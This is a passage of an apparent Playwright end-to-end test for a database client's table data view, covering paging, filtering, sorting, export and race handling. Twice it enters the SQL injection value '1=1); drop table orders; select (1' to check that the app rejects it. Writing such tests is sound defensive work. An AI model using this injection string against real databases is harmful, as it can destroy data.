    await page.waitForFunction((n) => document.querySelectorAll(".tabbar .tab").length === n, tabsBefore);
    // Cancel: a search over every table stops when asked, or ends first; either way it says so.
    await valueBox.fill("zzz-not-there");
    await searchData.click();
    const cancelSearch = search.getByRole("button", { name: "Cancel search" });
    if (await cancelSearch.isVisible().catch(() => false)) await cancelSearch.click().catch(() => undefined);
    await search.locator(".search-status", { hasText: /Search cancelled after|0 hits in 4 tables\./ }).waitFor();
    await searchData.waitFor();
    // Back to the explorer.
    await page.locator('[data-command="view.explorer"]').click();
    await search.waitFor({ state: "hidden" });
  }

  // The orders table from the explorer, whose Tables folder the windows step left open.
  step("table data: pages, WHERE and ORDER BY written and checked by the core", { needs: ["history: successes, error", "windows: a tab's results in their own window"] });
  await ordersNode.locator(".label").dblclick();
  assert.equal(await ordersNode.getAttribute("aria-expanded"), "false");
  await activeTabNamed("orders").waitFor();
  const range = panel.locator(".table-range");
  // What reads the tab's page again (a page button, a header click) replaces its grid: the one
  // shown goes away and another is mounted when the page arrives, and Apply is disabled until
  // then. A click sent in between reaches no grid, so wait for the new one (SDB-423).
  const tablePageReloadedBy = async (action) => {
    const shownGrid = await panel.locator(".grid-scroller").elementHandle();
    await action();
    await page.waitForFunction((grid) => !grid.isConnected, shownGrid);
    await panel.locator(".grid-scroller").waitFor();
    await page.waitForFunction(() => !document.querySelector('.tab-panel:not([hidden]) .table-bar button[type="submit"]')?.disabled);
  };
  await range.filter({ hasText: "rows 1–500" }).waitFor();
  await panel.getByText("This page only", { exact: true }).waitFor();
  // One raised panel below the tab strip (ADR-100): the object bar, the filter bar, the row edit
  // bar (only on rows the core says can be edited), the grid and the status line, as rows of the
  // panel in that order; the result's tools in the object bar, no result tabs.
  {
    const editability = panel.locator(".object-status .table-editability").filter({ hasText: /^(Editable|Read-only)/ });
    await editability.waitFor();
    const editable = (await editability.innerText()).startsWith("Editable");
    // A short label on the line, the core's whole answer in its tooltip and accessible
    // description (SDB-614).
    const said = await editability.evaluate((el) => ({
      label: el.textContent,
      title: el.getAttribute("title") ?? "",
      description: document.getElementById(el.getAttribute("aria-describedby") ?? "")?.textContent ?? "",
    }));
    assert.ok(["Editable", "Read-only"].includes(said.label), JSON.stringify(said));
    assert.ok(said.title.startsWith(said.label) && said.title.length > said.label.length && said.description === said.title, JSON.stringify(said));
    // The status line is one line at the smoke's window size: the pages, and the editability,
    // rows and time at the right of the same row (SDB-614).
    const statusLine = await panel.locator(".object-status").evaluate((el) => {
      const middle = (found) => {
        const box = found?.getBoundingClientRect();
        return box ? box.top + box.height / 2 : null;
      };
      return {
        height: el.getBoundingClientRect().height,
        bar: parseFloat(getComputedStyle(document.documentElement).getPropertyValue("--bar-h")),
        pager: middle(el.querySelector(".table-pager")),
        end: middle(el.querySelector(".object-status-end")),
        window: `${innerWidth}×${innerHeight}`,
      };
    });
    assert.ok(statusLine.pager !== null && statusLine.end !== null && Math.abs(statusLine.pager - statusLine.end) < 4, `one line: ${JSON.stringify(statusLine)}`);
    assert.ok(statusLine.height <= statusLine.bar + 2, `one bar high: ${JSON.stringify(statusLine)}`);
    if (editable) await panel.getByRole("button", { name: "Add row" }).and(panel.locator(":enabled")).waitFor();
    const look = await panel.locator(".object-panel").evaluate((el) => {
      const style = getComputedStyle(el);
      const probe = document.createElement("span");
      probe.style.borderColor = getComputedStyle(document.documentElement).getPropertyValue("--line-strong").trim();
      document.body.append(probe);
      const lineStrong = getComputedStyle(probe).borderTopColor;
      probe.remove();
      const top = (selector) => {
        const found = el.querySelector(selector);
        return found && found.getClientRects().length > 0 ? found.getBoundingClientRect().top : null;
      };
      return {
        rows: [...el.children].map((child) => child.classList[0]),
        shadow: style.boxShadow,
        radius: style.borderTopLeftRadius,
        border: style.borderTopColor,
        lineStrong,
        tops: [".object-bar", ".table-bar", ".grid-scroller", ".object-edit-row", ".object-status"].map(top),
        tools: !!el.querySelector(".object-bar .result-tools .export-button"),
        logo: !!el.querySelector(".object-bar .engine-icon"),
        object: el.querySelector(".object-bar .object-table")?.textContent ?? "",
        resultTabs: el.querySelectorAll(".result-tabs").length,
      };
    });
    assert.deepEqual(look.rows, ["object-bar", "table-bar", "results-pane"], JSON.stringify(look));
    assert.notEqual(look.shadow, "none", "the table data panel is raised");
    assert.equal(look.radius, "8px", "--radius-panel");
    assert.equal(look.border, look.lineStrong, "the raised panel's border is --line-strong");
    assert.ok(look.tools && look.logo && look.object === "orders", JSON.stringify(look));
    assert.equal(look.resultTabs, 0, "a table data tab has no result tabs");
    const tops = look.tops.filter((top, i) => i !== 3 || editable);
    assert.ok(tops.every((top) => top !== null), JSON.stringify(look.tops));
    assert.deepEqual([...tops].sort((a, b) => a - b), tops, `the bars in order: ${JSON.stringify(look.tops)}`);
    assert.equal(look.tops[3] === null, !editable, "the row edit bar only on editable rows");
    await shot("sdb-581-table-data-light");
    // Through Settings, as a user switches it (SDB-607), not only the page's attribute.
    await setTheme("dark", "dark");
    await shot("sdb-581-table-data-dark");
    await setTheme("light", "light");
  }
  const beforeRefresh = await panel.locator(".result-view").getAttribute("data-result");
  await panel.locator(".result-tools").getByRole("button", { name: "Refresh", exact: true }).click();
  await page.waitForFunction(([old]) => document.querySelector('.tab-panel:not([hidden]) .result-view')?.getAttribute("data-result") !== old, [beforeRefresh]);
  await range.filter({ hasText: "rows 1–500" }).waitFor();
  // Export takes every row the WHERE keeps, in the ORDER BY, not only the page on screen.
  await panel.getByRole("textbox", { name: "WHERE" }).fill("id > 49000");
  await panel.getByRole("textbox", { name: "ORDER BY" }).fill("id desc");
  await page.keyboard.press("Enter");
  await range.filter({ hasText: "rows 1–500" }).waitFor();
  {
    const path = join(userDir, "orders-filtered.csv");
    await page.evaluate((target) => (window.__spelaionSavePath = target), path);
    await panel.locator(".export-button").getByRole("button", { name: "Export…" }).click();
    const dialog = page.getByRole("dialog", { name: "Export result" });
    assert.ok(await dialog.getByRole("radio", { name: /^Every row the filter keeps/ }).isChecked());
    // The last export was JSON (SDB-66).
    await chooseExportFormat(dialog, "csv");
    await dialog.getByRole("button", { name: "Export…" }).click();
    await dialog.locator(".export-result", { hasText: "Exported 1,000 rows" }).waitFor();
    await dialog.getByRole("button", { name: "Close", exact: true }).click();
    await page.evaluate(() => delete window.__spelaionSavePath);
    const lines = readFileSync(path, "utf8").trimEnd().split("\r\n");
    assert.equal(lines.length, 1_001);
    assert.ok(lines[1].startsWith("50000,"), lines[1]);
    assert.ok(lines[1_000].startsWith("49001,"), lines[1_000]);
  }
  // The next export's defaults (SDB-66): chosen here, offered again after the app restarts.
  {
    const path = join(userDir, "orders-remembered.sql.gz");
    await page.evaluate((target) => (window.__spelaionSavePath = target), path);
    await panel.locator(".export-button").getByRole("button", { name: "Export…" }).click();
    const dialog = page.getByRole("dialog", { name: "Export result" });
    await chooseExportFormat(dialog, "csv");
    await dialog.getByRole("combobox", { name: /^Delimiter/ }).selectOption("|");
    await dialog.getByRole("checkbox", { name: "Column names as the first row" }).uncheck();
    await dialog.getByLabel("NULL as", { exact: true }).fill("(null)");
    await dialog.getByRole("combobox", { name: /^Encoding/ }).selectOption("windows1252");
    await dialog.getByRole("checkbox", { name: /^Escape formulas/ }).uncheck();
    await chooseExportFormat(dialog, "sqlInsert");
    await dialog.getByLabel("Rows per INSERT").fill("100");
    await dialog.getByRole("combobox", { name: /^Keywords/ }).selectOption("lower");
    await dialog.locator(".export-file summary").click();
    await dialog.getByRole("checkbox", { name: "Compress with gzip" }).check();
    await dialog.getByRole("button", { name: "Export…" }).click();
    await dialog.locator(".export-result", { hasText: "Exported 1,000 rows" }).waitFor();
    await dialog.getByRole("button", { name: "Close", exact: true }).click();
    await page.evaluate(() => delete window.__spelaionSavePath);
    const bytes = readFileSync(path);
    assert.deepEqual([bytes[0], bytes[1]], [0x1f, 0x8b], "a gzip file");
    // 1,000 rows, 100 per statement, in lower case.
    assert.equal(gunzipSync(bytes).toString("utf8").match(/^insert into /gm)?.length, 10);
  }
  await panel.getByRole("textbox", { name: "ORDER BY" }).fill("");
  await panel.getByRole("textbox", { name: "WHERE" }).fill("total > 1990");
  await page.keyboard.press("Enter");
  await range.filter({ hasText: "rows 1–264" }).waitFor();
  await panel.getByRole("button", { name: "Count", exact: true }).click();
  await range.filter({ hasText: "rows 1–264 of 264" }).waitFor();
  assert.ok(await panel.getByRole("button", { name: "Next page" }).isDisabled());
  await shot("05i-table-data");
  await panel.getByRole("textbox", { name: "WHERE" }).fill("");
  await panel.getByRole("button", { name: "Apply", exact: true }).click();
  await range.filter({ hasText: "rows 1–500" }).waitFor();
  await panel.locator(ROWS, { hasText: "500 rows" }).waitFor();
  // Hold count responses after the real command completes, so page and filter changes race
  // with an outstanding count deterministically, without slowing the database.
  await page.evaluate(() => {
    const original = window.fetch;
    const pending = [];
    window.__sdb141 = { original, pending };
    window.fetch = (url, ...args) => {
      const result = original(url, ...args);
      if (!String(url).endsWith("/count_table_rows")) return result;
      return new Promise((resolve, reject) => pending.push(() => result.then(resolve, reject)));
    };
  });
  await panel.getByRole("button", { name: "Count", exact: true }).click();
  await page.waitForFunction(() => window.__sdb141.pending.length === 1);
  const firstPageResult = await panel.locator(".grid-scroller").elementHandle();
  // The row edit bar's row keeps its height and the run's progress lies over the grid while the
  // next page or a refresh loads, so the grid does not move (SDB-613): the row's height, the
  // pane's top and the grid's own top (when it is drawn), every frame until the new page is.
  const sampleStill = () => panel.locator(".object-panel").evaluate((el) => {
    const top = (selector) => el.querySelector(selector)?.getBoundingClientRect().top ?? null;
    const look = () => ({
      row: el.querySelector(".object-edit-row")?.getBoundingClientRect().height ?? -1,
      pane: top(".results-pane") ?? -1,
      grid: top(".grid-scroller"),
    });
    const seen = [];
    window.__sdb613 = seen;
    const sample = () => {
      if (window.__sdb613 !== seen) return;
      seen.push(look());
      requestAnimationFrame(sample);
    };
    requestAnimationFrame(sample);
    return look();
  });
  const assertStill = async (before, what) => {
    const seen = await page.evaluate(() => {
      const frames = window.__sdb613;
      delete window.__sdb613;
      return frames;
    });
    assert.notEqual(before.grid, null, "the grid is drawn before the page loads");
    assert.ok(seen.some((frame) => frame.grid !== null), `frames with the grid were sampled across ${what}`);
    const moved = seen.filter((frame) => Math.abs(frame.row - before.row) > 0.5 ||
      Math.abs(frame.pane - before.pane) > 0.5 || (frame.grid !== null && Math.abs(frame.grid - before.grid) > 0.5));
    assert.deepEqual(moved, [], `the grid stays where it was across ${what}: ${JSON.stringify(before)}`);
  };
  {
    const before = await sampleStill();
    await panel.getByRole("button", { name: "Next page" }).click();
    await range.filter({ hasText: "rows 501–1,000" }).waitFor();
    await page.waitForFunction((button) => !button.isConnected, firstPageResult);
    await panel.locator(ROWS, { hasText: "500 rows" }).waitFor();
    await assertStill(before, "Next page");
  }
  await page.evaluate(() => window.__sdb141.pending.shift()());
  await range.filter({ hasText: "rows 501–1,000 of 50,000" }).waitFor();
  {
    const shown = await panel.locator(".result-view").getAttribute("data-result");
    const before = await sampleStill();
    await panel.locator(".result-tools").getByRole("button", { name: "Refresh", exact: true }).click();
    await page.waitForFunction(([old]) => document.querySelector('.tab-panel:not([hidden]) .result-view')?.getAttribute("data-result") !== old, [shown]);
    await range.filter({ hasText: "rows 501–1,000" }).waitFor();
    await panel.locator(ROWS, { hasText: "500 rows" }).waitFor();
    await assertStill(before, "Refresh");
  }
  await panel.getByRole("button", { name: "Count", exact: true }).click();
  await page.waitForFunction(() => window.__sdb141.pending.length === 1);
  await panel.getByRole("textbox", { name: "WHERE" }).fill("id > 49998");
  await panel.getByRole("button", { name: "Apply", exact: true }).click();
  await range.filter({ hasText: "rows 1–2" }).waitFor();
  await page.evaluate(() => window.__sdb141.pending.shift()());
  await twoFrames();
  assert.equal(await range.innerText(), "rows 1–2", "a count for the old filter is discarded");
  assert.equal(await panel.getByRole("textbox", { name: "WHERE" }).inputValue(), "id > 49998");
  await page.evaluate(() => {
    window.fetch = window.__sdb141.original;
    delete window.__sdb141;
  });
  await panel.getByRole("textbox", { name: "WHERE" }).fill("");
  await panel.getByRole("button", { name: "Apply", exact: true }).click();
  await range.filter({ hasText: "rows 1–500" }).waitFor();

  // On the orders table data tab the step before opened.
  step("table data: a page by its number, the last page, a row number and a row transposed (SDB-386)", { needs: ["table data: pages, WHERE and ORDER BY"] });
  {
    const pages = panel.locator(".object-status").getByRole("group", { name: "Pages" });
    const pageNumber = pages.getByRole("textbox", { name: "Page number" });
    await pageNumber.fill("7");
    await pageNumber.press("Enter");
    await range.filter({ hasText: "rows 3,001–3,500" }).waitFor();
    await panel.locator(ROWS, { hasText: "500 rows" }).waitFor();
    // The last page is counted first, then read: exact for the rows as they were counted.
    await pages.getByRole("button", { name: "Last page" }).click();
    await range.filter({ hasText: "rows 49,501–50,000 of 50,000" }).waitFor();
    await pages.getByText("of 100", { exact: true }).waitFor();
    assert.equal(await pageNumber.inputValue(), "100");
    // The range shows the asked-for page at once, while the page itself is still read: wait
    // for its grid, or the focus and Ctrl+G below go to the grid it replaces and are lost.
    await tablePageReloadedBy(() => pages.getByRole("button", { name: "First page" }).click());
    await range.filter({ hasText: "rows 1–500 of 50,000" }).waitFor();
    // Go to row 1,234 (Ctrl+G): the page that holds it is read and the row is selected; the
    // grid numbers the table's rows, not the page's.
    await panel.locator(".grid-scroller").waitFor();
    await panel.locator(".grid-scroller").focus();
    await page.keyboard.press("Control+g");
    const rowJump = panel.getByRole("dialog", { name: "Go to row" });
    await rowJump.getByRole("textbox", { name: "Go to row" }).fill("1234");
    await page.keyboard.press("Enter");
    await range.filter({ hasText: "rows 1,001–1,500" }).waitFor();
    // `id` is the table's primary key: the active cell's text says so after its value, as it
    // says a foreign key's (SDB-612).
    await panel.getByRole("grid").getByRole("gridcell", { name: /^Row 1,234, id \(INTEGER\): 1234 Primary key\.$/ }).waitFor();
    // Transpose rows: the selected row as a column, one row per column of the table.
    await panel.getByRole("button", { name: "Transpose rows" }).click();
    const transposed = panel.locator(".transposed-view");
    await transposed.getByText("Row 1,234 as a column", { exact: true }).waitFor();
    const transposedGrid = transposed.locator(".grid-scroller");
    await transposedGrid.waitFor();
    let tbox = await settledBox(transposedGrid);
    await page.mouse.click(tbox.x + 52 + 10, tbox.y + 34 + 10);
    await transposed.getByRole("gridcell", { name: /^Row 1, Column \(text\): id$/ }).waitFor();
    await page.keyboard.press("ArrowRight");
    await page.keyboard.press("ArrowRight");
    await transposed.getByRole("gridcell", { name: /^Row 1, 1234 \(text\): 1234$/ }).waitFor();
    await shot("05j-transposed-row");
    await panel.getByRole("button", { name: "Show rows" }).click();
    await transposed.waitFor({ state: "detached" });
    await tablePageReloadedBy(() => pages.getByRole("button", { name: "First page" }).click());
    await range.filter({ hasText: "rows 1–500" }).waitFor();
  }
  // A header click sorts in the server: ORDER BY written with the engine's quoting.
  {
    // The new page mounts a new grid: wait until it is laid out.
    let box = await settledBox(panel.locator(".grid-scroller"));
    // Each click reads the page again, which replaces the grid: the second click waits for the
    // new one, or it lands on the grid going away and is lost (SDB-423).
    await tablePageReloadedBy(() => page.mouse.click(box.x + 52 + 20, box.y + 18));
    await panel.locator('.grid-scroller[aria-label$="sorted by id, ascending"]').waitFor();
    await tablePageReloadedBy(() => page.mouse.click(box.x + 52 + 20, box.y + 18));
    await panel.locator('.grid-scroller[aria-label$="sorted by id, descending"]').waitFor();
    // The grid shows the sort at once; the ORDER BY is the core's answer, waited for on the
    // box itself (SDB-598).
    await page.waitForFunction((box) => box.value === "id DESC", await panel.getByRole("textbox", { name: "ORDER BY" }).elementHandle());
    await range.filter({ hasText: "rows 1–500" }).waitFor();
    // Shift+click adds a second column: the core writes both into the ORDER BY, and two more
    // Shift+clicks turn it descending and take it out again.
    {
      // The ORDER BY the core wrote for the click: it is written into the view together with the
      // page load starting, after the core answers, however long that takes (not polled for a
      // fixed time).
      const orderByBox = await panel.getByRole("textbox", { name: "ORDER BY" }).elementHandle();
      const orderBy = (text) => page.waitForFunction(([box, text]) => box.value === text, [orderByBox, text]);
      const shiftClick = async () => {
        // The sort shows at once, but the page the last click asked for is read after it and
        // mounts a new grid: a click before it is there would be lost. "Count" is disabled
        // while the page loads.
        await page.waitForFunction((button) => !button.disabled, await panel.getByRole("button", { name: "Count", exact: true }).elementHandle());
        await range.filter({ hasText: "rows 1–500" }).waitFor();
        await panel.locator(".grid-scroller").waitFor();
        await page.keyboard.down("Shift");
        const widths = (await panel.locator(".grid-scroller").getAttribute("data-column-widths")).split(",").map(Number);
        await page.mouse.click(box.x + 52 + widths[0] + 20, box.y + 18);
        await page.keyboard.up("Shift");
      };
      await shiftClick();
      await panel.locator('.grid-scroller[aria-label$="sorted by id, descending, then by customer_id, ascending"]').waitFor();
      await orderBy("id DESC, customer_id");
      assert.equal(await panel.locator(".grid-scroller").getAttribute("data-sort"), "0:desc,1:asc");
      await shiftClick();
      await panel.locator('.grid-scroller[aria-label$="sorted by id, descending, then by customer_id, descending"]').waitFor();
      await orderBy("id DESC, customer_id DESC");
      await shiftClick();
      await panel.locator('.grid-scroller[aria-label$="sorted by id, descending"]').waitFor();
      await orderBy("id DESC");
    }
    // The sort shows at once; the page it asked for is on its way (its ORDER BY above says the
    // load started) and mounts a new grid. "Count" is enabled again once that page's run has
    // ended, and the grid on screen then is the one that stays: click and copy there.
    await page.waitForFunction((button) => !button.disabled, await panel.getByRole("button", { name: "Count", exact: true }).elementHandle());
    await range.filter({ hasText: "rows 1–500" }).waitFor();
    const sortedGrid = await panel.locator(".grid-scroller").boundingBox();
    const copiedBefore = await page.evaluate(() => window.__copied.length);
    await page.mouse.click(sortedGrid.x + 52 + 20, sortedGrid.y + 34 + 12);
    await panel.getByRole("grid").getByRole("gridcell", { name: /^Row 1, id \(/ }).waitFor();
    await page.keyboard.press("Control+c");
    assert.equal((await copied(copiedBefore + 1)).trimEnd(), "50000");
  }
  // "Filter by this value" goes to the table's WHERE, written by the core.
  {
    const grid = await panel.locator(".grid-scroller").boundingBox();
    await page.mouse.click(grid.x + 52 + 20, grid.y + 34 + 12, { button: "right" });
    await openSubmenu(panel.locator(".result-grid-menu").getByRole("menuitem", { name: "Filter ▸" }));
    await panel.getByText("Added to the table's WHERE").waitFor();
    // The filtered page replaces the grid: the right-click below waits for the new one, or it
    // opens a menu on the grid going away and the menu goes with it.
    await tablePageReloadedBy(() => panel.getByRole("menuitem", { name: "id = 50000", exact: true }).click());
    await range.filter({ hasText: "rows 1–1" }).waitFor();
    assert.equal(await panel.getByRole("textbox", { name: "WHERE" }).inputValue(), "id = 50000");
    let box = await settledBox(panel.locator(".grid-scroller"));
    const widths = (await panel.locator(".grid-scroller").getAttribute("data-column-widths")).split(",").map(Number);
    const createdX = box.x + 52 + widths[0] + widths[1] + 20;
    await page.mouse.click(createdX, box.y + 34 + 12, { button: "right" });
    await openSubmenu(panel.locator(".result-grid-menu").getByRole("menuitem", { name: "Filter ▸" }));
    await panel.getByRole("menuitem", { name: /^created contains '/ }).click();
    // The active tab's own box: another table tab may be open (big_orders when run alone).
    await page.waitForFunction((input) => input.value.includes(" AND "), await panel.locator('input[aria-label="WHERE"]').elementHandle());
    assert.match(await panel.getByRole("textbox", { name: "WHERE" }).inputValue(), /^id = 50000 AND created LIKE '%\d{4}-\d{2}-\d{2}%' ESCAPE '!'$/);
    await range.filter({ hasText: "rows 1–1" }).waitFor();
    await shot("05i2-table-filter-by-value");
    // Names qualified with the table, written like the explorer's.
    box = await panel.locator(".grid-scroller").boundingBox();
    await page.mouse.click(box.x + 52 + 20, box.y + 18, { button: "right" });
    const before = await page.evaluate(() => window.__copied.length);
    await panel.locator(".result-grid-menu").getByRole("menuitem", { name: "Copy column names ▸" }).hover();
    await panel.getByRole("menuitem", { name: "Qualified with the table" }).click();
    assert.equal(await copied(before + 1), "orders.id");
  }
  // Two header clicks before the core answers the first (SDB-409): each asks the core for its
  // ORDER BY, and here the second click's answer is let through before the first one's. The
  // table must end as the second click asked. From "id DESC" the first click takes the column
  // out of the sort and the second sorts it ascending; the older answer, arriving last, used
  // to put "no order" back.
  {
    await page.evaluate(() => {
      const original = window.fetch;
      const pending = [];
      window.__sdb409 = { original, pending };
      window.fetch = (url, ...args) => {
        const result = original(url, ...args);
        if (!String(url).endsWith("/table_order_by")) return result;
        return new Promise((resolve, reject) => pending.push(() => result.then(resolve, reject)));
      };
    });
    const orderBy = panel.getByRole("textbox", { name: "ORDER BY" });
    assert.equal(await orderBy.inputValue(), "id DESC");
    const box = await panel.locator(".grid-scroller").boundingBox();
    await page.mouse.click(box.x + 52 + 20, box.y + 18);
    await page.waitForFunction(() => window.__sdb409.pending.length === 1);
    await page.mouse.click(box.x + 52 + 20, box.y + 18);
    await page.waitForFunction(() => window.__sdb409.pending.length === 2);
    // The second click's answer first: the table sorts ascending.
    await page.evaluate(() => window.__sdb409.pending[1]());
    await panel.locator('.grid-scroller[aria-label$="sorted by id, ascending"]').waitFor();
    await page.waitForFunction(() => document.querySelector('.tab-panel:not([hidden]) input[aria-label="ORDER BY"]')?.value === "id");
    // Then the first click's, late: it changes nothing.
    await page.evaluate(() => window.__sdb409.pending[0]());
    await twoFrames();
    assert.equal(await orderBy.inputValue(), "id", "an older click's answer does not replace the newer sort");
    await panel.locator('.grid-scroller[aria-label$="sorted by id, ascending"]').waitFor();
    await page.evaluate(() => {
      window.fetch = window.__sdb409.original;
      delete window.__sdb409;
    });
  }
  // What is typed cannot turn the page into another statement.
  await panel.getByRole("textbox", { name: "WHERE" }).fill("1=1); drop table orders; select (1");
  await page.keyboard.press("Enter");
  await panel.locator(".error-box", { hasText: "must not change the query" }).waitFor();
  await page.keyboard.press("Control+w");
  await activeTabNamed("orders").waitFor({ state: "detached" });

  // Needs (e2e/steps.mjs): orders from Shop's Tables folder, which the windows step left expanded; Shop's history off, as the history-disabled step left it, so the filters before were not remembered.
  step("table data: the filter box remembers the filters used and completes column names (SDB-381)", { needs: ["windows: a tab's results in their own window without running the query again, and a connection in its own window whose closing leaves the main window's sessions (SDB-30)", "history disabled: successful and failed SQL leave no entries"] });
  {
    const openOrders = async () => {
      await ordersNode.locator(".label").dblclick();
      await activeTabNamed("orders").waitFor();
    };
    const closeOrders = async () => {
      // Only once the page has finished: closing a tab whose query still runs asks first.
      await panel.locator(".statusline", { hasText: /rows · \d+ ms/ }).waitFor();
      await page.keyboard.press("Control+w");
      await activeTabNamed("orders").waitFor({ state: "detached" });
    };
    const where = panel.getByRole("textbox", { name: "WHERE" });
    const suggestions = panel.getByRole("listbox", { name: "Filters used on this table and its columns" });
    const offered = () => suggestions.getByRole("option").locator("code").allInnerTexts();
    // A filter is remembered once its page has loaded: the box asks the store then, and the
    // list shows it when the store answers, which a busy disk can make later than the page
    // and the keys that follow it (SDB-424). The open list takes the answer as it arrives.
    const offeredBecomes = async (expected) => {
      for (let i = 0; i < 50; i++) {
        if (JSON.stringify(await offered()) === JSON.stringify(expected)) return;
        await page.waitForTimeout(100);
      }
      assert.deepEqual(await offered(), expected);
    };
    await openOrders();
    await range.filter({ hasText: "rows 1–500" }).waitFor();
    assert.equal(await where.inputValue(), "", "no default filter yet");
    // This connection's query history is switched off (since the history steps), so the
    // filters the previous step used were not remembered: a filter holds values, as a query does.
    await where.click();
    await page.keyboard.press("ArrowDown");
    await page.waitForTimeout(300);
    assert.equal(await suggestions.count(), 0, "nothing remembered while the history is off");
    await setHistorySaving("Shop (SQLite)", true);
    // While a page loads, Apply is disabled and Enter in the box does nothing: each filter is
    // typed once the page before it is in, and each has its own number of rows to wait for.
    const pageIsIn = () => page.waitForFunction(() => !document.querySelector('.tab-panel:not([hidden]) .table-bar button[type="submit"]')?.disabled);
    for (const [filter, rows] of [["id > 49900", "rows 1–100"], ["total > 1990", "rows 1–264"]]) {
      await pageIsIn();
      await where.fill(filter);
      await page.keyboard.press("Enter");
      await range.filter({ hasText: rows }).waitFor();
      await panel.locator(".statusline", { hasText: /rows · \d+ ms/ }).waitFor();
    }
    await pageIsIn();
    // One the core refuses never loads a page, so it is never remembered.
    await where.fill("1=1); drop table orders; select (1");
    await page.keyboard.press("Enter");
    await panel.locator(".error-box", { hasText: "must not change the query" }).waitFor();
    // The down arrow on an empty box lists the filters that loaded a page, newest first.
    await where.fill("");
    await page.keyboard.press("ArrowDown");
    await suggestions.waitFor();
    await offeredBecomes(["total > 1990", "id > 49900"]);
    // Typing narrows the list and offers the table's columns; Enter takes the one chosen.
    await where.fill("tot");
    await page.waitForFunction(() => document.querySelectorAll(".tab-panel:not([hidden]) .table-filter-suggestions li").length === 2);
    assert.deepEqual(await offered(), ["total", "total > 1990"]);
    await page.keyboard.press("ArrowDown");
    await page.keyboard.press("Enter");
    assert.equal(await where.inputValue(), "total");
    await page.keyboard.type(" > 1990");
    await page.keyboard.press("Enter");
    await suggestions.waitFor({ state: "detached" });
    await range.filter({ hasText: "rows 1–264" }).waitFor();

    step("table data: a filter saved as the table's default opens with the table, and a value is picked from the column's most frequent ones");
    await panel.getByRole("button", { name: "Save this filter as the table's default: the tab opens with it" }).click();
    await panel.locator(".table-default-badge", { hasText: "Default" }).waitFor();
    const dropDefault = panel.getByRole("button", { name: "Drop the table's default filter (total > 1990)" });
    assert.equal(await dropDefault.getAttribute("aria-pressed"), "true");
    await shot("sdb-381-default-filter-light");
    await darkShot("sdb-381-default-filter-dark");
    // Closed and opened again: the tab opens with the default, checked again by the core, and
    // says it is the default.
    await closeOrders();
    await openOrders();
    await range.filter({ hasText: "rows 1–264" }).waitFor();
    assert.equal(await where.inputValue(), "total > 1990");
    await panel.locator(".table-default-badge", { hasText: "Default" }).waitFor();
    // The reopened page has finished (its rows painted) before its grid is right-clicked.
    await panel.locator(".statusline", { hasText: /rows · \d+ ms/ }).waitFor();
    // The custom filter's value, picked from the values the server counted with the tab's filter.
    {
      let box = await settledBox(panel.locator(".grid-scroller"));
      await page.mouse.click(box.x + 52 + 20, box.y + 34 + 12, { button: "right" });
      const cellMenu = panel.locator(".result-grid-menu");
      await cellMenu.waitFor();
      await openSubmenu(cellMenu.getByRole("menuitem", { name: "Filter ▸" }));
      await panel.getByRole("menuitem", { name: "Custom filter…" }).click();
      const dialog = page.getByRole("dialog", { name: "Custom filter" });
      await dialog.getByLabel("Column").selectOption({ label: "customer_id" });
      await dialog.getByRole("button", { name: "Show the most frequent values" }).click();
      const top = dialog.getByRole("list", { name: "Most frequent values" });
      await top.waitFor();
      const first = top.getByRole("button").first();
      const picked = await first.locator("code").innerText();
      assert.match(picked, /^\d+$/);
      await first.click();
      assert.equal(await dialog.getByRole("textbox", { name: "Value" }).inputValue(), picked);
      await shot("sdb-381-top-values-light");
      await darkShot("sdb-381-top-values-dark");
      await dialog.getByRole("button", { name: "Filter", exact: true }).click();
      await dialog.waitFor({ state: "detached" });
      await page.waitForFunction(
        (wanted) => document.querySelector('.tab-panel:not([hidden]) input[aria-label="WHERE"]')?.value === wanted,
        `total > 1990 AND customer_id = ${picked}`,
      );
      // The page of the picked value, not the one before it (which read "rows 1–264"): the
      // most frequent customer has a handful of these orders. Until it has loaded, Apply is
      // disabled and Enter in the box does nothing.
      await page.waitForFunction(() => {
        const shown = document.querySelector(".tab-panel:not([hidden]) .table-range")?.textContent?.trim() ?? "";
        return /^rows 1–\d+$/.test(shown) && shown !== "rows 1–264";
      });
      await panel.locator(".statusline", { hasText: /rows? · \d+ ms/ }).waitFor();
      await page.waitForFunction(() => !document.querySelector('.tab-panel:not([hidden]) .table-bar button[type="submit"]')?.disabled);
      // No longer the default filter: the badge is gone until it is applied again.
      await panel.locator(".table-default-badge").waitFor({ state: "detached" });
    }
    // Back on the default, the star drops it; the table then opens with every row again.
    await where.fill("total > 1990");
    await page.keyboard.press("Enter");
    await range.filter({ hasText: "rows 1–264" }).waitFor();
    await dropDefault.click();
    await panel.locator(".table-default-badge").waitFor({ state: "detached" });
    await panel.getByRole("button", { name: "Save this filter as the table's default: the tab opens with it" }).waitFor();
    await closeOrders();
    await openOrders();
    await range.filter({ hasText: "rows 1–500" }).waitFor();
    assert.equal(await where.inputValue(), "");
    await closeOrders();
    // As the steps after this one expect it.
    await setHistorySaving("Shop (SQLite)", false);
  }

  step("column filters: match case, and match all of them or any (SDB-381)");
  {
    const names = await newQuery("Shop (SQLite)", "select 'Ada' as name union all select 'ada' union all select 'Bob';");
    await run(names);
    await names.locator(ROWS, { hasText: "3 rows" }).waitFor();
    const addFilter = async (value) => {
      const box = await settledBox(names.locator(".grid-scroller"));
      await page.mouse.click(box.x + 80, box.y + 34 + 12, { button: "right" });
      await openSubmenu(names.getByRole("menuitem", { name: "Filter ▸" }));
      await names.getByRole("menuitem", { name: "Custom filter…" }).click();
      const dialog = page.getByRole("dialog", { name: "Custom filter" });
      // Only a table data tab offers the server's most frequent values.
      assert.equal(await dialog.getByRole("button", { name: "Show the most frequent values" }).count(), 0);
      await dialog.getByLabel("Value").fill(value);
      await dialog.getByRole("button", { name: "Filter", exact: true }).click();
      await dialog.waitFor({ state: "detached" });
    };
    const bar = names.getByRole("toolbar", { name: "Column filters" });
    const matchMode = bar.getByRole("group", { name: "How the conditions combine" });
    await addFilter("ada");
    await names.locator(ROWS, { hasText: "2 of 3 rows" }).waitFor();
    // One condition: nothing to combine yet, but its text can tell upper case from lower.
    assert.equal(await matchMode.count(), 0);
    // The box is ticked once the core has filtered: a click, then the rows.
    await bar.getByLabel("Match case").click();
    await names.locator(ROWS, { hasText: "1 of 3 rows" }).waitFor();
    assert.ok(await bar.getByLabel("Match case").isChecked());
    await addFilter("Bob");
    await names.locator(ROWS, { hasText: "0 of 3 rows" }).waitFor();
    assert.equal(await matchMode.getByRole("button", { name: "Match all", exact: true }).getAttribute("aria-pressed"), "true");
    await matchMode.getByRole("button", { name: "Match any", exact: true }).click();
